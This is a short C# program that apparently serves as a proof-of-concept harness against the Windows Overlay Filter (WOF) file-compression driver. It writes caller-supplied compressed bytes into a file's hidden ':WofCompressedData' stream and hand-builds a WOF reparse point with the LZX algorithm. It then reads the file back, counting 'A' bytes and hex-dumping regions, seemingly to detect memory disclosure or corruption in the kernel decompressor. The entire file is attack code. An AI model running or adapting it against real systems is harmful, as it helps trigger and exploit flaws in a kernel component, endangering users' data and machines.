using System; using System.IO; using System.Runtime.InteropServices; using Microsoft.Win32.SafeHandles;
class W {
  [DllImport("kernel32.dll",SetLastError=true,CharSet=CharSet.Unicode)] static extern SafeFileHandle CreateFileW(string n,uint a,uint s,IntPtr sa,uint c,uint f,IntPtr t);
  [DllImport("kernel32.dll",SetLastError=true)] static extern bool DeviceIoControl(SafeFileHandle h,uint code,byte[] inb,int inl,byte[] outb,int outl,out int ret,IntPtr ov);
  static string Hex(byte[] b,int off,int n){ var s=new System.Text.StringBuilder(); for(int i=off;i<off+n&&i<b.Length;i++) s.Append(b[i].ToString("x2")); return s.ToString(); }
  static void Main(string[] a){
    string mode=a[0], path=a[1];
    if (mode=="make") {
      byte[] chunk=Convert.FromBase64String(a[2]);
      File.Delete(path);
      using (var fs=new FileStream(path,FileMode.CreateNew)) { fs.SetLength(32768); }
      // write the compressed stream
      using (var fs=new FileStream(new SafeFileHandle(CreateFileW(path+":WofCompressedData",0x40000000,0,IntPtr.Zero,2,0,IntPtr.Zero).DangerousGetHandle(),true),FileAccess.Write)) { fs.Write(chunk,0,chunk.Length); }
      Console.WriteLine("stream written");
      var h=CreateFileW(path,0x40000000|0x80000000,0,IntPtr.Zero,3,0x00200000|0x02000000,IntPtr.Zero);
      Console.WriteLine("open for reparse: "+(!h.IsInvalid)+" err="+Marshal.GetLastWin32Error());
      // REPARSE_DATA_BUFFER: tag, len, reserved, data = WOF_EXTERNAL_INFO{1,2} + FILE_PROVIDER_EXTERNAL_INFO_V1{1,algo=1 LZX,flags 0}
      byte[] rb=new byte[8+8+12];
      BitConverter.GetBytes(0x80000017u).CopyTo(rb,0); BitConverter.GetBytes((ushort)20).CopyTo(rb,4);
      BitConverter.GetBytes(1u).CopyTo(rb,8); BitConverter.GetBytes(2u).CopyTo(rb,12);
      BitConverter.GetBytes(1u).CopyTo(rb,16); BitConverter.GetBytes(1u).CopyTo(rb,20); BitConverter.GetBytes(0u).CopyTo(rb,24);
      int r; bool ok=DeviceIoControl(h,0x900a4,rb,rb.Length,null,0,out r,IntPtr.Zero);
      Console.WriteLine("FSCTL_SET_REPARSE_POINT WOF ok="+ok+" err="+Marshal.GetLastWin32Error());
      h.Close();
    } else {
      try {
        byte[] d=File.ReadAllBytes(path);
        int na=0, firstNonA=-1; for(int i=0;i<d.Length;i++){ if(d[i]==0x41) na++; else if(firstNonA<0) firstNonA=i; }
        Console.WriteLine("read len="+d.Length+" A-count="+na+" firstNonA="+firstNonA);
        Console.WriteLine("head: "+Hex(d,0,64)); Console.WriteLine("mid : "+Hex(d,16000,64)); Console.WriteLine("tail: "+Hex(d,d.Length-160,160));
      } catch (Exception e) { Console.WriteLine("read failed: "+e.GetType().Name+": "+e.Message); }
    }
  }
}
